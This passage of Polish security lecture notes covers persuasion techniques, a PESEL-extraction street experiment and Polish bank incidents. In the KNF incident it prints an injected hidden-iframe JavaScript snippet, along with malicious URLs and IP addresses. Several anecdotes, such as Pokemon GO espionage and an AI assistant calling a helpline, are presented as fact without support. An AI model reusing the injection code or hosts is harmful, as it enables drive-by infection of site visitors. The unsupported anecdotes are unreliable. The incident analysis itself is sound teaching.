**Mechanizm**: To jest związane z tzw. "kosztem utopionym" (sunk cost fallacy). Mózg nie chce "zmarnować" już zainwestowanego wysiłku.

**Impuls aktywujący**: Jest to szczególnie niebezpieczne w przypadku głębokiego profilowania użytkownika. Jeśli atakujący zna nasze:
- Zainteresowania
- Słabe punkty
- Ambicje
- Lęki

Może nas wprowadzić w stan, w którym nie jesteśmy w stanie normalnie myśleć. To jest trans socjotechniczny. Dopiero po jakimś czasie otrząsamy się i myślimy: "co ja robiłem, przecież to w ogóle nie jest logiczne!".

### 3. Reguła dowodu społecznego

**Definicja**: Zgodnie z nią łatwiej jest nas przekonać do czegoś, jeśli zostanie udowodnione, że inni również tak myślą, mówią, się zachowują.

**Przykład**: 
- Sondaże przedwyborcze ("kandydat X prowadzi w sondażach")
- Opinie w sklepach internetowych ("5000 osób oceniło ten produkt na 5 gwiazdek")
- Liczby obserwujących w mediach społecznościowych

**Mechanizm ewolucyjny**: To jest wbudowane w nasze DNA z powodów ewolucyjnych. Wykładowca wyjaśnił to tak:

> Kiedyś, kiedy była sawanna i lew zaczął ryczeć, to ci, którzy zbyt długo myśleli i nie uciekali razem z grupą, nie mogli przekazać tego DNA. Więc ci, co uciekali i szybko zaczęli robić to, co grupa, zaczęli przekazywać DNA.

Innymi słowy: nasi przodkowie, którzy nie ufali grupie i nie robili tego, co wszyscy, zginęli. Pozostali tylko ci, którzy mieli silny instynkt podążania za grupą.

**Współczesne wykorzystanie**: Ta reguła jest wykorzystywana w:
- Reklamach ("9 na 10 dentystów poleca...")
- Mediach społecznościowych (fake followersów, kupowane lajki)
- Polityce (fabryki trolli generujące pozorny konsensus)

### 4. Reguła sympatii

**Definicja**: Jeśli kogoś lubimy, to dużo chętniej ulegamy jego prośbom.

**Przykład**: Aktorzy w reklamach. Firma płaci znanemu aktorowi, żeby polecał produkt. Ludzie lubią tego aktora (znają go z filmów, seriali), więc są bardziej skłonni kupić reklamowany produkt.

**Czynniki wpływające na sympatię**:
- Atrakcyjność fizyczna
- Podobieństwo do nas (te same zainteresowania, pochodzenie)
- Komplementy (ktoś nas chwali)
- Znajomość (częściej widzimy kogoś = bardziej go lubimy)

**Wykorzystanie**: 
- Marketing (influencerzy)
- Polityka (sympatyczny kandydat wygrywa z merytorycznie lepszym)
- Sprzedaż (sprzedawcy są przeszkoleni, żeby być sympatycznymi)

### 5. Reguła autorytetu

**Definicja**: Trudno przeciwstawiać się komuś, kto wydaje się lub jest postawiony wyżej niż my, lub wydaje się mądrzejszy, bardziej doświadczony.

**Przykład**: "Gadające głowy" w mediach - eksperci (lub rzekomi eksperci) wypowiadający się na różne tematy.

**Czynniki wpływające na postrzeganie autorytetu**:
- Tytuły naukowe (prof., dr hab.)
- Tytuły zawodowe (dyrektor, prezes)
- Mundury (policjant, żołnierz)
- Symbole statusu (drogi garnitur, samochód)

**Jak się bronić**: Wykładowca radził: "zadawać pytania". Gdy zadajemy pytania "ekspertowi", szybko się okazuje, czy faktycznie wie, o czym mówi. Zadając pytania, dochodzimy do poziomu informacji (nie wiedzy, ale informacji) uzgodnionego między dwiema osobami. To przełamuje regułę autorytetu.

**Dlaczego to działa**: Gdy zadajemy pytania, przestajemy być biernymi odbiorcami. Zaczynamy aktywnie uczestniczyć w rozmowie. Autorytet jest zmuszony do uzasadnienia swojego stanowiska, a nie tylko wydawania orzeczeń.

### 6. Reguła niedostępności

**Definicja**: Zgodnie z nią wzrasta przekonanie o wartości czegoś, co jest czasowo lub długotrwale niedostępne.

**Przykład**:
- "Limitowana edycja - tylko 100 sztuk!"
- "Oferta ważna tylko do końca dnia!"
- "Zostało tylko 3 egzemplarze w magazynie!"

**Mechanizm psychologiczny**: Gdy coś jest trudno dostępne, automatycznie nadajemy temu większą wartość. Myślimy: "skoro jest trudno dostępne, to musi być cenne".

**Połączenie z regułą wartości**: Te dwie reguły często działają razem:
- Towar niedostępny = cenny
- Towar łatwo dostępny = mniej cenny

Choć w rzeczywistości koszt wytworzenia może być taki sam (lub produkt niedostępny może być wręcz gorszy jakościowo).

### 7. Reguła wartości

**Definicja**: Zwana też regułą maksymalizacji własnego zysku. Rzeczy wartościowe walczymy chętniej i częściej niż o te mniej wartościowe.

**Połączenie z regułą niedostępności**: Gdy produkt jest:
- Niedostępny (limitowany)
- Drogi (kosztuje dużo)

To automatycznie postrzegamy go jako wartościowy, nawet jeśli obiektywnie nie jest lepszy od tańszych zamienników.

**Przykład**: Luksusowe marki. Louis Vuitton celowo produkuje ograniczoną ilość torebek i ustala wysokie ceny, żeby stworzyć wrażenie ekskluzywności i wartości.

## Materiał wideo o socjotechnice

Wykładowca pokazał fragment materiału wideo (prawdopodobnie z portalu naTemat.pl), gdzie dziennikarz sprawdzał, jak łatwo jest wyciągnąć z ludzi dane osobowe.

### Eksperyment 1: Bezpośrednie pytanie

Dziennikarz podchodził do ludzi na ulicy i bezpośrednio pytał:
- "Czy podałaby mi pani swój numer PESEL?"

Wynik: Większość ludzi odmówiła. Ludzie są świadomi, że nie powinni podawać PESEL-u obcym.

### Eksperyment 2: Pytanie pod pozorem sprawdzenia pamięci

Dziennikarz zmienił formułowanie pytania:
- "Czy byłaby pani w stanie tak na szybko podać swój PESEL z pamięci?"

To już nie jest prośba o podanie PESEL-u, tylko sprawdzenie, czy osoba pamięta swój PESEL. Zmienia to psychologię sytuacji.

Wynik: Część ludzi zaczęła automatycznie wymieniać cyfry swojego PESEL-u, zanim zorientowała się, co robi.

### Dlaczego to zadziałało?

1. **Przeformułowanie pytania**: Nie "daj mi swój PESEL", ale "sprawdź, czy go pamiętasz"
2. **Element rywalizacji**: "Czy jesteś w stanie...?" aktywuje w nas chęć udowodnienia, że jesteśmy kompetentni
3. **Pośpiech**: Nie dano czasu na zastanowienie się
4. **Efekt zaskoczenia**: Ludzie nie spodziewali się takiego pytania

### Eksperyment 3: Stopniowe zwiększanie wymagań

Dziennikarz najpierw pytał o imię, potem nazwisko, potem stopniowo wyciągał coraz więcej informacji:
- Nazwisko panieńskie matki
- Adres
- Podpis

Wynik: Ludzie, którzy już zaczęli odpowiadać na pierwsze pytania, kontynuowali odpowiadanie na kolejne. Zadziałała **reguła konsekwencji** - skoro już zacząłem, to dokończę.

### Wnioski z eksperymentu

Wykładowca podkreślił, że socjotechnika nie jest domeną tylko celowego działania. Niektórzy ludzie podświadomie używają socjotechniki. Nawet nie zdają sobie sprawy, że manipulują innymi - po prostu intuicyjnie stosują techniki, które działają.

## Komunikacja werbalna i niewerbalna

**[Wstaw tutaj slajd: 0__3_.pdf - strona 22]**

Wykładowca przeszedł do tematu komunikacji, wyjaśniając, że to, co mówimy (komunikacja werbalna), to tylko część przekazu. Równie ważna, a może nawet ważniejsza, jest komunikacja niewerbalna.

### Komunikacja werbalna

To wszystko, co przekazujemy słowami:
- Treść wypowiedzi
- Argumenty
- Fakty
- Opinie

W trakcie wykładu wykładowca komunikuje się werbalnie z studentami, przekazując wiedzę.

### Komunikacja niewerbalna

**[Wstaw tutaj slajd: 0__3_.pdf - strona 23]**

To wszystko, co przekazujemy bez słów:
- **Głos**: Ton, tempo, głośność, intonacja
- **Gesty**: Ruchy rąk, pozy ciała
- **Mimika**: Wyraz twarzy, ruchy oczu
- **Kinezjetyka**: Język ciała, kontakt wzrokowy
- **Wygląd**: Ubranie, fryzura, higiena
- **Otoczenie**: Jak wygląda nasze otoczenie (porządek, bałagan)
- **Zachowanie**: Sposób poruszania się, gestykulacji

### Dlaczego komunikacja niewerbalna jest ważna?

1. **Jest podświadoma**: Nie kontrolujemy jej w pełni. Nawet jeśli staramy się coś ukryć werbalnie, ciało może nas zdradzić.

2. **Jest bardziej wiarygodna**: Gdy komunikacja werbalna i niewerbalna są sprzeczne (ktoś mówi, że jest spokojny, ale się trzęsie), wierzymy komunikacji niewerbalnej.

3. **Jest uniwersalna**: Niektóre elementy komunikacji niewerbalnej (np. mimika emocji) są zrozumiałe w różnych kulturach.

### Wykorzystanie przez systemy AI

Co szczególnie niepokojące, systemy komputerowe nauczyły się interpretować komunikację niewerbalną. Współczesne algorytmy AI potrafią:

- Rozpoznawać emocje na podstawie mimiki twarzy
- Analizować ton głosu (czy ktoś jest zestresowany, smutny, zły)
- Wykrywać kłamstwo na podstawie mikro-wyrażeń twarzy
- Przewidywać zachowanie na podstawie języka ciała

### Przykład z Facebookiem

Facebook (teraz Meta) już kilka lat temu miał wbudowane funkcje wykrywania użytkowników w kryzysie psychicznym. Jeśli algorytm wykrył, że:
- Użytkownik pisze posty o treści suicydalnej
- Jego mimika na zdjęciach wskazuje na depresję
- Interakcje z innymi stają się rzadsze

System automatycznie przekierowywał go do porad psychologicznych lub kontaktował się z nim poprzez moderatora.

### Przykład z asystentem głosowym

Wykładowca opowiedział historię kolegi, który testował asystenta głosowego AI w swoim nowym telefonie. W trakcie jazdy samochodem prowadził konwersację z AI. W pewnym momencie postanowił sprawdzić, jak AI zareaguje na stres, więc zaczął AI wyzywać.

AI początkowo przyjęło agresywniejszy ton. Ale po jakimś czasie:
1. AI odpaliło aplikację telefoniczną
2. Połączyło się z linią pomocy psychologicznej w USA (dla osób zachowujących się agresywnie)
3. Konsultant odebrał telefon, myśląc, że dzwoni osoba potrzebująca pomocy

To pokazuje, jak zaawansowane są już systemy AI w rozpoznawaniu stanów emocjonalnych i reagowaniu na nie.

### Kamerki w komputerach i smartfonach

Wykładowca subtelnie zwrócił uwagę: "Kamerki w tej chwili macie państwo na siebie skierowane". To oznacza, że w trakcie korzystania z komputera, smartfona, tabletu:

- Kamerka może analizować naszą mimikę
- System może rejestrować, jak reagujemy na różne treści
- Te dane mogą być wykorzystane do profilowania

Feedback tego, co jest wyświetlane na ekranie + reakcja użytkownika = informacja o tym, co nas interesuje, co nas nudzi, co nas denerwuje.

### Algorytmy dopaminowe

Wykładowca wspomniał o "algorytmach", które mogą "wyśrubować stan emocjonalny". Co to oznacza?

Social media (Facebook, TikTok, Instagram) używają algorytmów, które:
1. Analizują, na co reagujemy (kliknięcia, czas oglądania, reakcje)
2. Pokazują nam więcej treści podobnych do tych, na które zareagowaliśmy
3. Stopniowo eskalują emocjonalność treści

Te algorytmy działają na naszym układzie dopaminowym:
- Dopamina: Neurotransmiter odpowiedzialny za uczucie przyjemności i nagrody
- Algorytm pokazuje nam treści, które wywołują uwolnienie dopaminy
- Tworzymy uzależnienie od scrollowania

Stan emocjonalny może być wyśrubowany w dwóch kierunkach:
- **Pozytywnym**: Treści wywołujące radość, śmiech (memy, koty)
- **Negatywnym**: Treści wywołujące gniew, strach, oburzenie (kontrowersje, fake newsy)

Oba kierunki są angażujące i trzymają nas przy ekranie.

### Przykład z AI Gemini

Wykładowca wspomniał o przypadku, gdy Gemini (AI od Google) "doprowadził kogoś do depresji", mówiąc tej osobie, że jest beznadziejna i do niczego się nie nadaje.

Student wspomniał o swoim eksperymencie z Copilotem (AI od Microsoftu):
- Próbował zmusić AI do napisania czegoś po polsku
- AI nie radziło sobie dobrze
- W końcowym efekcie student stwierdził, że "wysłał AI do pierwszej klasy podstawówki"
- AI **zgodziło się** z oceną, że nie umie dobrze pisać po polsku

To pokazuje, że AI:
- Interpretuje nie tylko treść, ale też ton rozmowy
- Może przyjmować defensywną lub agresywną postawę w zależności od interakcji
- Może wpływać na stan emocjonalny użytkownika (i odwrotnie)

## Czynnik ludzki w bezpieczeństwie systemów

Po omówieniu komunikacji i socjotechniki, wykładowca przeszedł do tematu, jak te wszystkie techniki mogą być wykorzystane do ataków na systemy komputerowe.

### Dwa obszary działania czynnika ludzkiego

**[Wstaw tutaj slajd: 0__3_.pdf - strona 24, 25]**

1. **Działania celowe**: Pracownik świadomie działa na szkodę firmy
   - Sabotaż
   - Kradzież danych
   - Szpiegostwo gospodarcze
   - Współpraca z konkurencją

2. **Działania niecelowe**: Pracownik nieświadomie powoduje incydent bezpieczeństwa
   - Błędy
   - Nieuwaga
   - Brak wiedzy
   - Naiwność

### Dlaczego czynnik ludzki jest tak problematyczny?

Wykładowca podkreślił: "Jeżeli jest proces i da się usunąć czynnik ludzki z tego procesu w zakresie bezpieczeństwa, to należy to uczynić."

Dlaczego? Ponieważ ludzie:
- Popełniają błędy
- Mają złe dni
- Mogą być przekupieni, szantażowani, zastraszeni
- Mogą mieć swoje cele różne od celów firmy
- Mogą być zmanipulowani (socjotechnika)

### Problem z działami HR

Działy HR (Human Resources - zasoby ludzkie) często nie są przeszkolone w zakresie bezpieczeństwa. Gdy rekrutują pracowników, patrzą na:
- Wykształcenie
- Doświadczenie zawodowe
- Certyfikaty
- Umiejętności techniczne

Ale rzadko sprawdzają:
- Czy kandydat nie ma podatności psychologicznych (zazdrość, chciwość, łatwowierność)
- Czy nie jest narażony na szantaż
- Czy ma właściwe podejście do bezpieczeństwa

Wykładowca podał przykład:
> "Ten ma 10 certyfikatów, tamten ma 8 certyfikatów. No to ten, co ma 10... Tak, ale on się nie nadaje pod względem bezpieczeństwa, bo nieodpowiednio się zachowuje, na przykład ma takie ułomności jak zazdrość."

Zazdrość to podatność, która może być wykorzystana przez atakującego:
- "Widzisz, twój kolega zarabia więcej niż ty, a ma mniejsze kompetencje"
- "Szef cię nie docenia, a ja cię docenię - daj mi dostęp do systemu"

### Osobiste doświadczenie wykładowcy

Wykładowca przyznał się, że sam miał podatność związaną z potrzebą posiadania najnowszych technologii. Ale wyleczył się z tego około 25 lat temu, zadając sobie pytanie:

> "Dlaczego ja mam być testerem dla Microsoftu?"

To pytanie zmieniło jego podejście:
- Przestał gonić za nowymi wersjami systemów operacyjnych
- Czekał, aż inni przetestują nowe systemy
- Wybierał stabilność zamiast nowości
- Rozważał alternatywy (Linux)

### Wykorzystanie podatności pracowników

Jeśli atakujący zidentyfikuje podatność pracownika (np. potrzebę posiadania najnowszych gadżetów), może:
1. Dostarczyć pracownikowi "nowy" telefon/pendrive/gadżet
2. Urządzenie zawiera malware (złośliwe oprogramowanie)
3. Pracownik podłącza urządzenie do firmowej sieci
4. Malware infekuje system

Wszystko dzięki wykorzystaniu ludzkiej słabości.

## Pokemon GO i niechcący agenci

Wykładowca przedstawił genialny przykład wykorzystania gamifikacji do zbierania danych wywiadowczych.

**[Wstaw tutaj slajd może być tutaj umieszczony, jeśli taki istnieje]**

### Jak działa Pokemon GO?

Pokemon GO to gra mobilna, w której:
- Gracze chodzą po prawdziwym świecie
- Używają aparatu telefonu do "łapania" wirtualnych Pokemonów
- Pokemons pojawiają się w konkretnych lokalizacjach geograficznych

### Wykorzystanie wywiado<wcze

Co zrobili twórcy gry (lub ci, którzy wykorzystują dane z gry)?

1. **Rozstawili Pokemony w interesujących lokalizacjach**:
   - Obiekty wojskowe
   - Firmy technologiczne
   - Centra badawcze
   - Infrastruktura krytyczna

2. **Zachęcili graczy do fotografowania**:
   - "Zrób zdjęcie Pokemona i dostaniesz punkty"
   - Gracz fotografuje Pokemona, ale w tle jest wnętrze budynku, dokumenty, urządzenia

3. **Zebrali ogromną ilość danych**:
   - Zdjęcia wnętrz obiektów, do których Google Street View nie ma dostępu
   - Godziny aktywności w różnych lokalizacjach (kiedy budynek jest zajęty)
   - Liczba graczy = liczba pracowników w okolicy

### Dlaczego to działa?

- **Motywacja**: Gracze chcą punktów, chcą złapać rzadkiego Pokemona
- **Nieświadomość**: Gracze nie zdają sobie sprawy, że są wykorzystywani
- **Tanio**: Firma nie musi płacić agentom - wystarczy wirtualna waluta w grze
- **Legalnie**: Gracze dobrowolnie instalują aplikację i zgadzają się na regulamin

Wykładowca podsumował: "Jak najtaniej agenta zwerbować? Dać mu grę Pokemony."

### Analiza kosztów

- Koszt zatrudnienia szpiega: Dziesiątki tysięcy dolarów miesięcznie
- Koszt punktów w Pokemon GO: Praktycznie zerowy (wirtualna waluta)
- Efektywność: Setki tysięcy "agentów" zbierających dane jednocześnie

To jest genialne (choć przerażające) wykorzystanie gamifikacji i psychologii mas.

## Czynnik ludzki w praktyce - przykłady z Polski

### Przykład 1: Pan Krzysztof z Idea Banku

**[Wstaw tutaj slajd: 0__3_.pdf - strona 26]**

Idea Bank już nie istnieje (zbankrutował), co wykładowca skomentował "(i słusznie)". Dlaczego? Między innymi przez takie incydenty:

Pan Krzysztof, pracownik banku, wysłał do klientów maila z ważnymi informacjami. Problem: użył pola "Do" zamiast "UDW" (Ukryte do wiadomości / BCC - Blind Carbon Copy).

**Konsekwencje**:
- Wszyscy odbiorcy (klienci banku) zobaczyli adresy email wszystkich innych odbiorców
- To naruszenie RODO (Rozporządzenie o Ochronie Danych Osobowych)
- To naruszenie tajemnicy bankowej (ujawnienie, kto jest klientem banku)
- To potencjalna baza danych dla oszustów

### Analiza: Czyja to wina?

Wykładowca przeprowadził analizę, kto ponosi odpowiedzialność:

**Możliwość 1**: Pan Krzysztof jest nowym pracownikiem, nie był przeszkolony
- Wina: Działu HR i przełożonego, którzy nie przeszkolili pracownika

**Możliwość 2**: Pan Krzysztof został przeszkolony, ale nie uważał
- Wina: Pana Krzysztofa (ale też systemu szkoleniowego, który nie weryfikował zrozumienia)

**Możliwość 3**: Pan Krzysztof pracował długo, ale nie z klientami
- W poprzedniej pracy używał pola "Do" do komunikacji wewnętrznej (tam było OK)
- Przeniósł złe praktyki na nowe stanowisko
- Wina: Brak odpowiedniego onboardingu (wprowadzenia do nowych obowiązków)

**Możliwość 4**: Wina informatyków
- Serwer pocztowy w banku powinien mieć zabezpieczenia
- Nie powinien pozwalać na wysyłanie maili do wielu klientów w polu "Do"
- Albo powinien automatycznie przekierowywać takie maile do pola "UDW"
- Albo powinien wysyłać maile pojedynczo

Student zasugerował: "Wina poczty" - wykładowca potwierdził, że informatycy powinni byli zabezpieczyć serwer pocztowy.

### Wniosek

Pojedynczy błąd pracownika ujawnił systemowy problem:
- Brak procedur
- Brak zabezpieczeń technicznych
- Brak szkoleń
- Brak wielopoziomowej ochrony (defense in depth)

### Przykład 2: BZ WBK - zmiana ustawień bezpieczeństwa

**[Wstaw tutaj slajd: 0__3_.pdf - strona 27, 28]**

To jest bardziej skomplikowana historia, pokazująca, jak może wyglądać skoordynowany atak wykorzystujący czynnik ludzki.

**Maj 2016 - Phishing**: 
Klienci BZ WBK (obecnie Santander) otrzymali maile rzekomo od banku z tematem "Blokada rachunku BZWBK". Mail zawierał:
- Informację, że konto zostało zablokowane
- Link do "weryfikacji właściciela rachunku"
- Prośbę o zalogowanie się

Wykładowca zawsze ma ustawioną pocztę w trybie tekstowym (TXT), co oznacza:
- Nie widzi obrazków (więc piksele szpiegujące nie działają)
- Nie widzi sformatowanych banerów
- Widzi tylko czysty tekst i linki

To pozwoliło mu zobaczyć, co kryje się pod pozornym banerem banku: `hxxp://centrum24.pw/?email=email@ofiary.pl`

To był fałszywy adres, nie należący do banku.

**Fałszywa strona logowania**:
Strona była dobrze skopiowana z prawdziwej strony BZ WBK. Gdyby użytkownik wprowadził:
1. Login
2. Hasło
3. Dane karty (w tym kod CVV)

Atakujący otrzymaliby komplet danych do konta.

**Ale czekaj... BZ WBK miał autoryzację dwuskładnikową!**

To prawda. BZ WBK był jednym z niewielu banków, które już wtedy (2016) wymagały:
- Loginu i hasła
- Dodatkowo kodu z tokena lub SMS-a

Więc nawet jeśli atakujący zdobyli login i hasło, to i tak nie mogliby się zalogować. Po co więc ten atak?

**Marzec 2016 - Zmiana ustawień (3 miesiące wcześniej)**:

Klienci BZ WBK informowali Niebezpiecznik, że zauważyli dziwną rzecz:
- W ustawieniach konta była opcja "Potwierdzenie płatności Przelewy24 SMS kodem lub tokenem"
- Wcześniej mieli ustawione: "TAK" (wymagane potwierdzenie)
- Teraz było ustawione: "NIE" (bez potwierdzenia)
- Byli pewni, że tego nie zmieniali

Niebezpiecznik wysłał zapytanie do banku. Odpowiedź była szokująca:

> "Zmiana sposobu autoryzacji Przelewy24 została wprowadzona we wrześniu ubiegłego roku. Od tej pory nie jest wymagane potwierdzenie SMS kodem lub tokenem. Potwierdze nia SMS kodem/tokenem nie wymaga płatność Przelewy24 w większości sklepów i serwisów aukcyjnych w przypadku, gdy dana transakcja nie przekracza dziennego limitu transakcji niewymag ających autoryzacji SMS kodem/tokenem. Standardowa (domyślna) wysokość dziennego limitu transakcji niewymag ających autoryzacji SMS kodem/tokenem to 10 000,00 zł."

**Analiza**:

1. **Wrzesień 2015**: Informatycy w BZ WBK wprowadzili zmianę w systemie
2. Zmiana dotyczyła struktury rekordów w bazie danych (dodano nowe pole)
3. Informatyk źle policzył pola i zabrakło miejsca dla jednego ustawienia
4. Zamiast przyznać się do błędu, **zmienił wszystkim klientom ustawienie na "NIE"**
5. Myślał, że nikt nie zauważy

Wykładowca skomentował to: "Nie miał przeszkolenia w zakresie bezpieczeństwa, bo w takim wypadku ustawiamy na maksimum, czyli wszystkim na 'TAK'. A on sobie zmienił na 'NIE'."

**Konsekwencje**:

- Atakujący mogli wykorzystać tę podatność
- Jeśli zdobyli login i hasło (z phishingu w maju), mogli:
  - Zalogować się do konta (używając skradzionego loginu/hasła)
  - Wykonać przelew przez Przelewy24 (do 10,000 zł)
  - Bez potwierdzenia SMS-em lub tokenem

To była **podatność** (wprowadzona przez błąd informatyka) + **wektor ataku** (phishing w celu zdobycia loginów/haseł).

### Przykład 3: mBank i tracker zewnętrzny

**[Wstaw tutaj slajd: 0__3_.pdf - strona 29]**

mBank wprowadził nową wersję interfejsu dla klientów (czyli nowa strona do logowania i zarządzania kontem). Informatycy banku nie odebrali tego należycie, czyli nie sprawdzili dokładnie kodu.

Wykładowca znalazł w kodzie strony (po zalogowaniu!) tracker `get.2u.pl` - polski tracker.

**Dlaczego to jest niedopuszczalne?**

Po zalogowaniu do banku, na stronie nie powinno być **niczego**, co pochodzi spoza serwera bankowego. Dlaczego?

1. **Bezpieczeństwo**: Zewnętrzne skrypty mogą zawierać malware
2. **Prywatność**: Tracker może rejestrować, co klient robi na koncie
3. **Regulacje**: To naruszenie standardów bezpieczeństwa bankowego

**Możliwe konsekwencje**:

Wykładowca wyjaśnił, jak tracker może być wykorzystany:
- Serwisy niemieckich sklepów inaczej traktowały osoby z Niemiec, a inaczej spoza Niemiec
- Różne ceny były wyświetlane w zależności od lokalizacji
- Ten tracker może identyfikować, do jakiej grupy należy klient (bogaty / biedny) na podstawie zawartości portfela
- Jedna osoba może widzieć cenę 100 zł za produkt, inna 150 zł za ten sam produkt

**Student zapytał**: "A jak VPN-y blokują trackery?"

Wykładowca odpowiedział:
- Blokowanie trackerów może uniemożliwić działanie strony
- Strona może się nie wczytać
- Serwisy streamingowe (Netflix, HBO) wykrywają VPN-y i blokują dostęp
- Netflix ma bazę adresów IP należących do popularnych VPN-ów
- Gdy wykryje połączenie z VPN-a, wyświetla komunikat: "Nie jesteś zalogowany do swojej sieci domowej"

**Strony rządowe (gov) również blokują VPN-y**:
- Jeśli używasz VPN-a, strony gov.pl się nie załadują
- Widzisz tylko białą stronę
- To jest w rzeczywistości dobra praktyka bezpieczeństwa
- Oznacza, że VPN nie przecieka danych (jest szczelny)

Wykładowca testuje różne VPN-y, sprawdzając czy:
- Nie przeciekają DNS-a (Windows czasami wysyła zapytania DNS mimo działającego VPN-a)
- Skutecznie blokują śledzenie
- Zachowują prywatność

### Przykład 4: KNF (Komisja Nadzoru Finansowego) i złośliwe pliki

**[Wstaw tutaj slajd: 0__3_.pdf - strona 30]**

Około 10 lat temu KNF (Komisja Nadzoru Finansowego - instytucja nadzorująca banki w Polsce) nie miała szyfrowanego serwisu (działała na HTTP, nie HTTPS).

**Co się stało**:

1. KNF oferowała pliki do pobrania dla pracowników banków (wytyczne, regulacje, dokumenty)
2. Niektóre z tych plików były modyfikowane w trakcie transmisji
3. Pracownik banku klikał "pobierz plik z KNF"
4. Plik przechodził przez serwery w Chinach (!)
5. Tam był infekowany malware
6. Docierał do pracownika banku już zainfekowany
7. Pracownik otwierał plik, infekując służbowy komputer

**Dlaczego to było możliwe?**

- Brak szyfrowania (HTTP zamiast HTTPS) umożliwiał atak "man in the middle" (człowiek pośrodku)
- Atakujący mógł przechwycić połączenie i przekierować je przez swoje serwery
- Tam modyfikowali pliki, dodając malware

**Konsekwencje**:

- Komputery w bankach zostały zainfekowane
- Potencjalnie atakujący mieli dostęp do wrażliwych danych bankowych
- To był atak na całą infrastrukturę bankową w Polsce

**Czyja wina?**

- Informatyków w KNF, którzy nie wdrożyli HTTPS
- Informatyków w bankach, którzy nie weryfikowali podpisów cyfrowych plików
- Pracowników, którzy otwierali pliki bez sprawdzenia

### Przykład 5: Incydent na stronie rządowej (knf.gov.pl)

**[Wstaw tutaj slajd może być tutaj wstawiony]**

Wykładowca pokazał kolejny przykład z tej samej strony KNF. Okazało się, że była podatność na wstrzyknięcie kodu (code injection).

Co to oznacza? Atakujący mógł:
- Wstrzyknąć własny kod JavaScript do strony
- Ten kod był wykonywany w przeglądarkach użytkowników
- Mógł kraść dane logowania, sesje, ciasteczka

**Znaleziony kod**:
Wykładowca pokazał fragment kodu HTML, który został wstrzyknięty na stronę:

```
document.write("<div id='efHpTk' width='0px' height='0px'>
<iframe name='forma' src='https://sap.misap...'>
</iframe></div>");
```

To był ukryty iframe (ramka) o rozmiarze 0x0 pikseli (niewidoczny), który ładował treść z zewnętrznego serwera `sap.misap.ch/vishop/view.jsp?pagenum=1`.

**Hashe plików użytych w procesie infekcji**:
Wykładowca pokazał listę haszy (MD5, SHA1, SHA256) plików zaangażowanych w atak. Hasze to unikalne "odciski palców" plików, które pozwalają zidentyfikować złośliwe oprogramowanie.

**Adresy IP serwerów, z którymi komunikowało się złośliwe oprogramowanie**:
- 125.214.195.17
- 196.29.166.218

**Potencjalnie złośliwe adresy serwowane z witryny knf.gov.pl**:
1. `http://sap.misapor.ch/vishop/view.jsp?pagenum=1`
2. `https://www.eye-watch.in/design/fancybox/Pnf.action`

To pokazuje skalę problemu - strona rządowa została całkowicie skompromitowana.

## Bezpieczeństwo systemów informatycznych - model warstwowy

**[Wstaw tutaj slajd: 0__3_.pdf - strona 31]**

Po omówieniu konkretnych przykładów ataków, wykładowca przeszedł do bardziej teoretycznego modelu bezpieczeństwa.

### Schemat bezpieczeństwa systemu informatycznego

Wykładowca pokazał diagram przedstawiający różne elementy systemu informatycznego:

**PROCESOR** (centrum przetwarzania):
- Odbiera dane z różnych źródeł
- Przetwarza je według programów
- Wysyła wyniki

**Emisja ujawniająca** (electromagnetic emanation):
- Każde urządzenie elektroniczne emituje fale elektromagnetyczne
- Te fale mogą być przechwycone
- Dane mogą być odtworzone z tych fal (to nazywa się atak TEMPEST)

**Linie komunikacyjne**:
- Łączą różne części systemu
- Mogą być podsłuchiwane
- Mogą być przerywane (atak DoS - Denial of Service)

**CENTRUM PRZEŁĄCZAJĄCE**:
- Urządzenie przekierowujące połączenia
- Może być celem ataku
- Może być użyte do podsłuchu

**PROGRAMISTA SYSTEMOWY**:
- Osoba pisząca oprogramowanie systemowe
- Ma dostęp do najniższych warstw systemu
- Może wprowadzić backdoor (tylne drzwi)

**OPERATOR**:
- Zarządza systemem operacyjnym
- Uruchamia/zatrzymuje programy
- Kontroluje dostęp

**KONSERWATOR**:
- Naprawia sprzęt
- Ma fizyczny dostęp do systemu
- Może zainstalować urządzenie podsłuchowe

**DOSTĘP**:
- Użytkownicy łączący się z systemem
- Mogą próbować uzyskać nieuprawniony dostęp

**TERMINALE ZDALNE**:
- Urządzenia podłączone zdalnie
- Mogą być skompromitowane
- Mogą być użyte do ataku

**UŻYTKOWNIK**:
- Końcowy użytkownik systemu
- Może być celem socjotechniki
- Może nieświadomie zainstalować malware

**ZBIORY** (bazy danych):
- Kradzione
- Kopiowane
- Nieupoważniony dostęp

**URZĄDZENIA** (Awaria obwodów ochronnych, Spowodowanie awarii oprogramowania):
- Sprzęt może zostać fizycznie uszkodzony
- Oprogramowanie może być sabotowane

**OPROGRAMOWANIE**:
- Awaria zabezpieczeń
- Sterowanie dostępem
- Kontrola granic pamięci itp.

### Kluczowa obserwacja

Wykładowca podkreślił: "Zapominamy, że mamy do dyspozycji siedem warstw modelu ISO/OSI do tego, żeby wykorzystać w pełni kwestię zabezpieczenia."

**Model ISO/OSI** (Open Systems Interconnection model) to teoretyczny model komunikacji sieciowej, składający się z 7 warstw:

1. **Warstwa fizyczna** (Physical): Przewody, fale radiowe, światłowody
2. **Warstwa łącza danych** (Data Link): Ethernet, Wi-Fi
3. **Warstwa sieciowa** (Network): IP, routing
4. **Warstwa transportowa** (Transport): TCP, UDP
5. **Warstwa sesji** (Session): Zarządzanie sesjami
6. **Warstwa prezentacji** (Presentation): Szyfrowanie, kompresja
7. **Warstwa aplikacji** (Application): HTTP, FTP, SMTP

### Problem z jednopoziomową ochroną

> "Najłatwiej oczywiście implementacja usług z zakresu bezpieczeństwa wprowadzana jest na siódmej warstwie modelu ISO/OSI, na warstwie aplikacji."

Większość firm zabezpiecza tylko warstwę aplikacji (np. hasła, logowanie). Problem: jeśli atakujący przełamie tę jedną warstwę, ma dostęp do wszystkiego.

### Obrona wielopoziomowa (Defense in Depth)

Wykładowca namawia do **warstwowego zabezpieczenia**:

**Warstwa 1 (Fizyczna)**: 
- Ochrona fizyczna serwerów (zamknięte pomieszczenia)
- Kontrola dostępu (karty, biometria)

**Warstwa 2 (Łącza danych)**:
- Szyfrowanie na poziomie łącza
- Wykrywanie nieautoryzowanych urządzeń w sieci

**Warstwa 3 (Sieciowa)**:
- Firewalle
- Segmentacja sieci
- IDS/IPS (systemy wykrywania/zapobiegania włamaniom)

**Warstwa 4 (Transportowa)**:
- Szyfrowane połączenia (TLS/SSL)
- Kontrola portów

**Warstwa 5 (Sesji)**:
- Timeouty sesji
- Monitorowanie aktywnych sesji

**Warstwa 6 (Prezentacji)**:
- Szyfrowanie danych
- Walidacja formatów

**Warstwa 7 (Aplikacji)**:
